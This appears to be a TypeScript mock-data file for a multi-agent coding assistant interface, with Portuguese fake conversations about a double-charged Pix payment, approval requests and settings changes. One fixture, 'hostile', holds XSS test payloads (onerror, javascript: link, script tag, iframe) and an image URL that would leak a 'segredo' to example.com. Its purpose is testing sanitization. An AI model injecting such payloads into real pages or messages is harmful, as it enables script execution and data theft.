/** Made-up project used while the server does not exist. Same content as the approved drawing. */
import { ALONE } from '../agents'
import { PAGE } from '../conversation.svelte'
import { dateOf } from '../page-format'
import type {
  Activity,
  Agent,
  AnsweredRequest,
  AnswerSource,
  Approval,
  Conversation,
  ConversationSummary,
  DiffLine,
  Handoff,
  Engine,
  Folder,
  Message,
  Profile,
  Request,
  Step,
  Workspace,
  Home,
  Item,
} from '../protocol'

export const DAY = 86_400_000
export const at = (hour: number, minute: number): number => new Date().setHours(hour, minute, 0, 0)
export const yesterday = (hour: number): number => at(hour, 0) - DAY

/** A bot of a scene where only who it is and what it looks like matter. */
export const bot = (id: string, name: string, role: string, shape: Agent['shape'], color: Agent['color']): Agent => ({
  id,
  name,
  role,
  engine: 'claude',
  model: 'Sonnet 5.6',
  shape,
  color,
})

export const agents: Agent[] = [
  { id: 'nina', name: 'Nina', role: 'Escreve o servidor', team: { delegates: true, calls: [], depth: 3 }, engine: 'claude', model: 'Opus 5.6', shape: 'arch', color: 'orange', spentUsd: 9.1, limitUsd: 20, freeSince: at(14, 32), browses: true },
  { id: 'ivo', name: 'Ivo', role: 'Revisa e testa', engine: 'claude', model: 'Sonnet 5.6', shape: 'leaf', color: 'green', freeSince: at(13, 52) },
  { id: 'tobias', name: 'Tobias', role: 'Cuida das integrações', engine: 'codex', model: 'GPT-5.6', shape: 'clover', color: 'blue', freeSince: at(14, 10) },
  { id: 'dora', name: 'Dora', role: 'Desenha as telas', engine: 'codex', model: 'GPT-5.6', shape: 'shield', color: 'pink', freeSince: yesterday(17) },
]

export const models: Workspace['models'] = { claude: ['Opus 5.6', 'Sonnet 5.6', 'Haiku 5.5'], codex: ['GPT-5.6', 'GPT-5.6 mini'] }

const instructions: Record<string, string> = {
  nina: 'Você cuida do servidor do agenda-facil, em Rust.\n\nAntes de mudar um arquivo, leia os testes que passam por ele. Depois de mudar, rode os testes e conte o resultado.\n\nExplique em português simples, em até cinco linhas.',
}

/** What the server keeps about each agent beyond what the workspace tells. The main one starts with the calendar and the e-mail. */
export function profileOf({ id, name, role, engine, model, shape, color, limitUsd, team = ALONE, browses }: Agent, main = false): Profile {
  const tools = { files: true, commands: true, web: false, browser: browses === true, connectors: [], skills: [], calendar: main, mail: main }
  return { name, role, engine, model, shape, color, limitUsd, team, tools, instructions: instructions[id] ?? '', autonomy: 'ask' }
}

const reviewing: Activity = {
  agentId: 'ivo',
  state: 'working',
  since: Date.now() - 46_000,
  step: { kind: 'read', target: 'checkout.rs' },
}

export const inMinutes = (minutes: number): number => Date.now() + minutes * 60_000

function commandRequest(id: string, command: string, reason: string, minutesLeft: number): Approval {
  return { id, kind: 'command', target: command, command, reason, expiresAt: inMinutes(minutesLeft) }
}

const pushRequest = commandRequest(
  'envio',
  'git push origin corrige-pix',
  'A correção passou nos 38 testes. Quero enviar o ramo corrige-pix para o repositório.',
  12,
)

// The server has a push answered by itself.
pushRequest.weight = 'alone'

export const address = typeof location === 'undefined' ? undefined : new URLSearchParams(location.search)
// `each` in the address: the first one is asked every time, as the server says of what reaches outside.
if (address?.has('each')) pushRequest.eachTime = true

const installRequest = commandRequest(
  'instalar',
  'cargo add whatsapp-cloud',
  'Preciso dela para falar com a API do WhatsApp. É de código aberto e a licença é MIT.',
  41,
)

const waitingFor = (agentId: string, messageId: string, { kind, target }: Approval, minutes: number): Activity => ({
  agentId,
  state: 'waiting',
  since: inMinutes(-minutes),
  messageId,
  approval: { kind, target },
})

const asked = (conversationId: string, title: string, agentId: string, messageId: string, approval: Approval, when: number): Request => ({
  conversationId,
  projectId: 'agenda',
  title,
  messageId,
  agentId,
  at: when,
  approval,
})

export const requests: Request[] = [
  asked('pix', 'Pix cobrado em dobro', 'nina', 'pix-2', pushRequest, inMinutes(-3)),
  asked('whatsapp', 'Lembrete por WhatsApp', 'tobias', 'zap-2', installRequest, inMinutes(-1)),
]

function past(agentId: string, command: string, answer: NonNullable<Approval['answer']>, answeredAt: number): AnsweredRequest {
  const approval = { ...commandRequest(command, command, '', 0), answer }
  return { ...asked('agenda', 'Tela de agenda no celular', agentId, command, approval, answeredAt), answeredAt }
}

export const answeredBefore: AnsweredRequest[] = [
  past('ivo', 'cargo test', 'once', at(14, 20)),
  past('dora', 'rm -r telas-antigas', 'refuse', at(13, 41)),
  past('tobias', 'docker restart banco', 'expired', at(13, 5)),
]

const step = (id: string, kind: Step['kind'], target: string, more: Partial<Step>): Step => ({
  id,
  kind,
  target,
  status: 'done',
  ...more,
})

const thing = (id: string, kind: string, title: string, hour: number, more: Partial<Item> = {}): Item => ({
  id,
  kind,
  title,
  list: '',
  text: '',
  data: {},
  day: dateOf(Date.now()),
  dueAt: at(hour, 0),
  zone: Intl.DateTimeFormat().resolvedOptions().timeZone,
  insist: false,
  version: 1,
  madeBy: 'owner',
  createdAt: at(8, 0),
  changedAt: at(8, 0),
  ...more,
})

export const dueToday: Item[] = [
  thing('dentist', 'appointment', 'Dentista', 14, { data: { where: 'Rua das Flores, 120' } }),
  thing('present', 'reminder', 'Buscar o presente', 18, { text: 'A loja fecha às 19:00' }),
  thing('light', 'bill', 'Conta de luz', 20, { data: { amount: { cents: 21490, currency: 'BRL' }, pay_code: '00020126demo' } }),
]

export const readyAtHome: Home['ready'] = [
  { conversationId: 'agenda', title: 'Tela de agenda no celular', agentId: 'dora', at: yesterday(17) },
  { conversationId: 'dependencias', title: 'Atualizar dependências', agentId: 'tobias', at: yesterday(11) - 3 * DAY },
]

/** The other projects, each with what was talked about in it. */
export const elsewhere: Record<string, ConversationSummary[]> = {
  loja: [{ id: 'vitrine', title: 'Vitrine nova', agentIds: ['dora'], latest: 'Dora terminou ontem' }],
  site: [],
}

export const workspace: Workspace = {
  project: { id: 'agenda', name: 'agenda-facil', path: '~/projetos/agenda-facil' },
  projects: [
    { id: 'agenda', name: 'agenda-facil', path: '~/projetos/agenda-facil', conversations: 5 },
    { id: 'loja', name: 'loja-da-ana', path: '~/projetos/loja-da-ana', conversations: 1 },
    { id: 'site', name: 'site-pessoal', path: '~/sites/site-pessoal', conversations: 0 },
  ],
  models,
  browser: true,
  agents,
  // The made-up project is one of who works with code, who has everything on.
  modes: [{ personId: 'owner', advanced: true }],
  conversations: [
    { id: 'pix', title: 'Pix cobrado em dobro', agentIds: ['nina', 'ivo'], latest: 'Nina espera você', waiting: 1 },
    { id: 'whatsapp', title: 'Lembrete por WhatsApp', agentIds: ['tobias'], latest: 'Tobias quer instalar algo', waiting: 1 },
    { id: 'agenda', title: 'Tela de agenda no celular', agentIds: ['dora', 'ivo'], latest: 'Dora terminou ontem', waiting: 0 },
    { id: 'dependencias', title: 'Atualizar dependências', agentIds: ['tobias'], latest: 'Tobias terminou na sexta', waiting: 0 },
    { id: 'ajustes', title: 'Mudar pela conversa', agentIds: ['nina'], latest: 'Nina mostra antes de mudar', waiting: 0 },
  ],
  spend: { usedUsd: 18.4, limitUsd: 50 },
  requests,
  live: [{ conversationId: 'pix', activity: reviewing }],
}

const changed: DiffLine[] = [
  { number: 41, kind: 'same', text: 'pub async fn cobrar(pedido: &Pedido) -> Result<Cobranca> {' },
  { number: 42, kind: 'removed', text: '    let id = Uuid::new_v4();' },
  { number: 42, kind: 'added', text: '    let id = pedido.chave_unica();' },
  { number: 43, kind: 'added', text: '    if let Some(feita) = buscar(&id).await? {' },
  { number: 44, kind: 'added', text: '        return Ok(feita);' },
  { number: 45, kind: 'added', text: '    }' },
  { number: 46, kind: 'same', text: '    pix::criar(id, pedido.valor).await' },
]

const before = `use crate::{pedido::Pedido, pix, Result};

/// Uma cobrança feita no banco.
#[derive(Debug, Clone)]
pub struct Cobranca {
    pub id: Uuid,
    pub valor: Centavos,
    pub situacao: Situacao,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Situacao {
    Aberta,
    Paga,
    Vencida,
}

impl Cobranca {
    pub fn esta_aberta(&self) -> bool {
        self.situacao == Situacao::Aberta
    }
}

/// Procura uma cobrança já feita com este identificador.
async fn buscar(id: &Uuid) -> Result<Option<Cobranca>> {
    let linha = banco::ler()
        .cobranca(id)
        .await?;
    Ok(linha.map(Cobranca::from))
}

pub async fn cancelar(id: &Uuid) -> Result<()> {
    if let Some(cobranca) = buscar(id).await? {
        if cobranca.esta_aberta() {
            pix::cancelar(id).await?;
        }
    }
    Ok(())
}
`

export const wholeFile: DiffLine[] = [
  ...before.split('\n').map((text, index): DiffLine => ({ number: index + 1, kind: 'same', text })),
  ...changed,
  { number: 47, kind: 'same', text: '}' },
]

export const pix: Conversation = {
  id: 'pix',
  title: 'Pix cobrado em dobro',
  agentIds: ['nina', 'ivo'],
  hasOlder: false,
  messages: [
    {
      id: 'pix-1',
      at: at(14, 31),
      text: 'O Pix cobra duas vezes quando a pessoa aperta o botão de novo. @Nina, acha a causa e corrige? @Ivo, revisa depois.',
    },
    {
      id: 'pix-2',
      agentId: 'nina',
      at: at(14, 32),
      text: 'Achei. Cada toque no botão cria uma cobrança com identificador novo. Agora o identificador vem do pedido, então o segundo toque devolve a cobrança que já existe.',
      steps: [
        step('a', 'read', 'checkout.rs', { tookMs: 800 }),
        step('b', 'edit', 'checkout.rs', { added: 4, removed: 1 }),
        step('c', 'command', 'cargo test pagamento', { tookMs: 12_000 }),
      ],
      // `took` in the address: the server told how long this answer took.
      ...(address?.has('took') && { tookMs: 22_000, spent: { waited: 0, opened: 900, thought: 6_000, tools: 12_800, wrote: 2_300 } }),
      approval: pushRequest,
    },
    {
      id: 'pix-3',
      agentId: 'ivo',
      at: at(14, 33),
      text: 'A correção está certa. Falta só um caso: a pessoa muda o valor do pedido e paga de novo. Estou conferindo se ',
      open: true,
    },
  ],
  activities: [
    reviewing,
    waitingFor('nina', 'pix-2', pushRequest, 3),
  ],
  changes: {
    agentId: 'nina',
    branch: 'corrige-pix',
    files: [{ path: 'src/checkout.rs', added: 4, removed: 1, lines: changed }],
    testsPassed: 38,
    reviews: [{ agentId: 'ivo', text: 'A busca pela cobrança já feita vem antes de criar. Está certo.' }],
    approvalMessageId: 'pix-2',
  },
  attachments: [
    { id: 'comprovante', name: 'comprovante.png', bytes: 240_000, kind: 'image' },
    { id: 'log', name: 'pagamentos.log', bytes: 1_200_000, kind: 'text' },
  ],
}

export const whatsapp: Conversation = {
  id: 'whatsapp',
  title: 'Lembrete por WhatsApp',
  agentIds: ['tobias'],
  hasOlder: false,
  messages: [
    { id: 'zap-1', at: at(13, 58), text: 'Avisar o cliente um dia antes da consulta, por WhatsApp.' },
    {
      id: 'zap-2',
      agentId: 'tobias',
      at: at(13, 59),
      text: 'Dá para fazer com a API oficial. Preciso de uma biblioteca que ainda não está no projeto.',
      steps: [step('a', 'search', 'agenda', { tookMs: 1300 })],
      approval: installRequest,
    },
  ],
  activities: [waitingFor('tobias', 'zap-2', installRequest, 1)],
  attachments: [],
}

const dependencias: Conversation = {
  id: 'dependencias',
  title: 'Atualizar dependências',
  agentIds: ['tobias'],
  hasOlder: false,
  messages: [
    { id: 'dep-1', at: at(9, 12), text: 'Atualiza as dependências que não quebram nada.' },
    {
      id: 'dep-2',
      agentId: 'tobias',
      at: at(9, 20),
      text: 'Atualizei 11 bibliotecas. Duas ficaram de fora porque mudam a forma de usar:\n\n- `axum`: troca a assinatura das rotas\n- `rusqlite`: exige uma versão nova do SQLite\n\nPosso cuidar delas em conversas separadas.',
      steps: [step('a', 'command', 'cargo test', { tookMs: 74_000 })],
    },
  ],
  activities: [],
  attachments: [],
}

/** The folders of the made-up computer, by the folder that holds them. */
export const folders: Record<string, Folder[]> = Object.fromEntries(
  Object.entries({
    '~': ['loja-antiga', 'projetos', 'sites'],
    '~/projetos': ['agenda-facil', 'loja-da-ana', 'painel-vendas', 'robo-de-precos'],
    '~/sites': ['site-pessoal'],
  }).map(([parent, names]) => [parent, names.map((name) => ({ name, path: `${parent}/${name}` }))]),
)

/** A folder the program is not allowed to read. */
export const LOCKED_FOLDER = '~/loja-antiga'

const LONG = 600

/** A conversation long enough to notice anything that grows with its size. */
export const history: Message[] = Array.from({ length: LONG }, (_, index): Message => {
  const base = { id: `agenda-${index}`, at: at(8, 0) + index * 60_000 }
  if (index % 3 === 0) return { ...base, text: `Pedido ${index / 3 + 1}: ajusta a tela de agenda para caber no celular.` }
  if (index % 3 === 1) {
    return {
      ...base,
      agentId: 'dora',
      text: `Ajustei. O que mudou:\n\n1. A **semana** virou uma lista por dia\n2. O botão de marcar ficou fixo embaixo\n\n\`\`\`css\n.dia {\n  display: grid;\n  gap: 12px;\n}\n\`\`\`\n\nVeja se o espaço entre os dias ficou bom.`,
      steps: [step('a', 'edit', 'agenda.css', { added: 12, removed: 5 })],
    }
  }
  return { ...base, agentId: 'ivo', text: 'Conferi em três tamanhos de tela. Nada quebrou.' }
})

const agenda: Conversation = {
  id: 'agenda',
  title: 'Tela de agenda no celular',
  agentIds: ['dora', 'ivo'],
  hasOlder: true,
  messages: history.slice(-PAGE),
  activities: [],
  attachments: [],
}

const vitrine: Conversation = {
  id: 'vitrine',
  title: 'Vitrine nova',
  agentIds: ['dora'],
  hasOlder: false,
  messages: [{ id: 'vitrine-1', at: yesterday(16), text: 'Monta a vitrine nova da loja.' }],
  activities: [],
  attachments: [],
}

const change = (id: string, setting: string, before: string, after: string) => ({ id, setting, before, after, undone: false })

/** Changing the program by asking: at once, on a yes, only on the screen, and what there is to ask. */
const ajustes: Conversation = {
  id: 'ajustes',
  title: 'Mudar pela conversa',
  agentIds: ['nina'],
  hasOlder: false,
  messages: [
    { id: 'aj-1', at: at(9, 0), text: 'muda pro tema escuro' },
    { id: 'aj-2', agentId: 'nina', at: at(9, 0), text: 'Pronto, está escuro neste aparelho.', adjustments: [change('aj-tema', 'theme', 'light', 'dark')] },
    { id: 'aj-3', at: at(9, 1), text: 'não me avisa nada depois das 22h' },
    { id: 'aj-4', agentId: 'nina', at: at(9, 1), text: 'Fechado. Só passa o que for urgente.', adjustments: [change('aj-silencio', 'quiet', 'off', '22:00-07:00')] },
    { id: 'aj-5', at: at(9, 2), text: 'troca a senha do meu e-mail' },
    { id: 'aj-6', agentId: 'nina', at: at(9, 2), text: 'Senha não passa pela conversa. Abri o lugar certo para você.', adjustments: [{ id: 'aj-email', setting: 'mail_account', undone: false }] },
    { id: 'aj-7', at: at(9, 3), text: 'o que posso mudar por aqui?' },
    { id: 'aj-8', agentId: 'nina', at: at(9, 3), text: 'Quase tudo de Configurações. Toque em um ou me peça:', adjustments: [{ id: 'aj-exemplos', setting: 'examples', undone: false }] },
    { id: 'aj-9', at: at(9, 4), text: 'liga o resumo da manhã' },
    {
      id: 'aj-10',
      agentId: 'nina',
      at: at(9, 4),
      text: 'Posso ligar. Confira antes:',
      approval: {
        id: 'aj-ligar',
        kind: 'adjust',
        target: 'settings_change',
        change: { setting: 'routine', name: 'Resumo da manhã', before: 'off', after: 'on' },
        expiresAt: inMinutes(60),
      },
    },
  ],
  activities: [],
  attachments: [],
}

const moved = (name: string) => ({ setting: 'moves', name, before: 'Codex', after: 'Claude' })

/** What is shown before being done when it is more than one thing, and what needs no bot. In no
 * list: it is only opened by its address. */
const mudar: Conversation = {
  id: 'mudar',
  title: 'Mudar pela conversa, mais',
  agentIds: ['nina'],
  hasOlder: false,
  messages: [
    { id: 'mu-1', at: at(9, 0), text: 'põe leite na lista' },
    {
      id: 'mu-2',
      agentId: 'nina',
      at: at(9, 0),
      text: 'Anotado: leite está na lista Compras.',
      adjustments: [{ id: 'mu-leite', setting: 'listed', name: 'leite', before: '', after: '1', undone: false }],
    },
    { id: 'mu-3', at: at(9, 1), text: 'desliga o Codex' },
    {
      id: 'mu-4',
      agentId: 'nina',
      at: at(9, 1),
      text: 'Dois bots usam o Codex. Eles passam para o Claude.',
      approval: {
        id: 'mu-codex',
        kind: 'adjust',
        target: 'settings_change',
        change: { setting: 'service', name: 'Codex', before: 'on', after: 'off', also: [moved('Tobias'), moved('Rui')] },
        expiresAt: inMinutes(60),
      },
    },
    { id: 'mu-5', at: at(9, 2), text: 'modo férias: pausa as rotinas e silencia tudo até dia 5' },
    {
      id: 'mu-6',
      agentId: 'nina',
      at: at(9, 2),
      text: 'Fica assim até o dia 5:',
      approval: {
        id: 'mu-ferias',
        kind: 'adjust',
        target: 'settings_change',
        change: {
          setting: 'many',
          name: 'Modo férias',
          before: '',
          after: '',
          also: [
            { setting: 'silence', before: 'off', after: 'until:2027-01-05' },
            { setting: 'routine_skip', name: 'Resumo da manhã', before: 'off', after: 'until:2027-01-05' },
          ],
        },
        expiresAt: inMinutes(60),
      },
    },
  ],
  activities: [],
  attachments: [],
}

export const conversations: Conversation[] = [pix, whatsapp, agenda, dependencias, vitrine, ajustes, mudar]

export function olderThan(messageId: string, until?: string): { messages: Message[]; hasOlder: boolean } {
  const end = history.findIndex((message) => message.id === messageId)
  const through = history.findIndex((message) => message.id === until)
  const start = Math.max(0, through < 0 ? end - PAGE : Math.min(through, end - PAGE))
  return { messages: history.slice(start, Math.max(0, end)), hasOlder: start > 0 }
}

/** Every state of the pill, all in one conversation. */
export const states: Conversation = {
  ...pix,
  activities: [
    reviewing,
    { agentId: 'nina', state: 'limit', usedUsd: 20, limitUsd: 20, of: 'agent' },
    { agentId: 'tobias', state: 'failed', kind: 'signedOut', message: 'codex: login expired' },
    { agentId: 'dora', state: 'queued', position: 2, afterAgentId: 'ivo' },
  ],
}

/** What usage limits show: an answer of another account, a turn stopped and one waiting. */
export const limits: Conversation = {
  ...pix,
  messages: [
    ...pix.messages,
    { id: 'another', agentId: 'ivo', at: at(14, 40), text: 'Conferi de novo.', switched: { account: 'Trabalho', why: 'limit' } },
  ],
  activities: [
    { agentId: 'nina', state: 'failed', kind: 'quotaExceeded', message: 'limit', resetsAt: at(23, 0) },
    { agentId: 'tobias', state: 'paused', until: at(23, 30) },
  ],
}

export const replies: Record<string, string> = {
  nina: 'Vou olhar isso agora. O caminho é curto:\n\n1. O pedido guarda a chave quando nasce.\n2. O pagamento usa **sempre** essa chave.\n\n```rust\nlet id = pedido.chave_unica();\n```\n\nDepois rodo os testes de `checkout` e volto com o resultado.',
  ivo: 'Conferi. O caso que faltava é o valor mudar entre um toque e outro, e ele também está coberto: valor diferente gera outra chave.',
  tobias: 'Entendi. A integração fica separada do pagamento, então nada do que já funciona muda.',
  dora: 'Boa. Deixo o botão desligado enquanto a cobrança está saindo, para o segundo toque nem acontecer.',
}

/** An answer as the drawing of "Perguntar sobre tudo" shows it, with where it came from. */
export const rent: Conversation = {
  id: 'aluguel',
  title: 'Aluguel',
  agentIds: ['nina'],
  hasOlder: false,
  messages: [
    { id: 'rent-1', at: at(9, 4), text: 'Quando vence o aluguel, e quando foi o último reajuste?' },
    { id: 'rent-2', agentId: 'nina', at: at(9, 5), text: 'O aluguel vence no dia 5, e o último reajuste foi em julho, de 4%.', sourced: true },
  ],
  activities: [],
}

export const rentSources: AnswerSource[] = [
  { kind: 'document', id: 'aluguel', title: 'Contrato do aluguel' },
  { kind: 'mail', id: 'casa.i.1.7', title: 'Reajuste do aluguel', day: `${new Date().getFullYear()}-07-02` },
]

/** An answer that something of the memory went with, as the drawing of "Lembrou" shows it. */
export const carService: Conversation = {
  id: 'revisao',
  title: 'Revisão do carro',
  agentIds: ['nina'],
  hasOlder: false,
  messages: [
    { id: 'car-1', at: at(9, 4), text: 'marca a revisão do carro' },
    {
      id: 'car-2',
      agentId: 'nina',
      at: at(9, 5),
      text: 'Marquei para quinta, às 9:00, na oficina de sempre. Levo em conta que você busca o Théo às 12:00.',
      sourced: true,
    },
  ],
  activities: [],
}

/** An answer that tries to run code and to call another site. */
export const hostile: Conversation = {
  ...dependencias,
  messages: [
    {
      id: 'hostile',
      agentId: 'tobias',
      at: at(9, 20),
      text: 'Veja: <img src=x onerror="alert(1)"> e [clique](javascript:alert(1)) e ![pixel](https://example.com/p.png?q=segredo) e [site](https://example.com).\n\n<script>alert(1)</script>\n\n<iframe src="https://example.com"></iframe>',
    },
  ],
}

const handoff = (to: string, task: string, status: Handoff['status'], minutes: number): Handoff => ({
  from: 'nina',
  to,
  task,
  status,
  at: inMinutes(-minutes),
  conversationId: 'pix',
  projectId: 'agenda',
})

export const handoffs: Handoff[] = [
  handoff('ivo', 'Conferir se o valor muda antes de pagar', 'running', 2),
  handoff('dora', 'Botão que não aceita dois toques', 'done', 20),
  handoff('tobias', 'Avisar no WhatsApp quando a cobrança falhar', 'queued', 1),
]

/** One agent waiting for another it asked, which already answered a first time. */
export const teamwork: Conversation = {
  id: 'pix',
  title: 'Pix cobrado em dobro',
  agentIds: ['nina', 'ivo'],
  hasOlder: false,
  messages: [
    { id: 'time-1', at: at(14, 2), text: 'O Pix está cobrando em dobro. Resolve?' },
    {
      id: 'time-2',
      agentId: 'nina',
      at: at(14, 3),
      text: 'Vou pedir ao Ivo para conferir o caso do valor.',
      open: true,
      steps: [step('pedir', 'ask', 'Ivo', { status: 'running' })],
    },
    {
      id: 'time-3',
      agentId: 'ivo',
      at: at(14, 4),
      text: 'Conferi: valor diferente gera outra chave.',
      asked: { agentId: 'nina', task: 'Conferir se o valor muda antes de pagar', insteadOf: 'tobias' },
    },
  ],
  activities: [{ agentId: 'nina', state: 'working', since: inMinutes(-1), step: { kind: 'ask', target: 'Ivo' } }],
}

/** What the coordinator of the demo proposes, whatever the goal. */
export function proposedFor(engine: Engine, model: string): Profile[] {
  const one = (name: string, role: string, more: Partial<Profile>): Profile => ({
    ...profileOf({ id: '', name, role, engine, model, shape: 'arch', color: 'orange' }),
    instructions: `Você ${role.toLocaleLowerCase()}.`,
    ...more,
  })
  return [
    one('Lia', 'Coordena o time', { team: { ...ALONE, delegates: true } }),
    one('Beto', 'Revisa o que foi feito', { shape: 'leaf', color: 'green', autonomy: 'read' }),
  ]
}
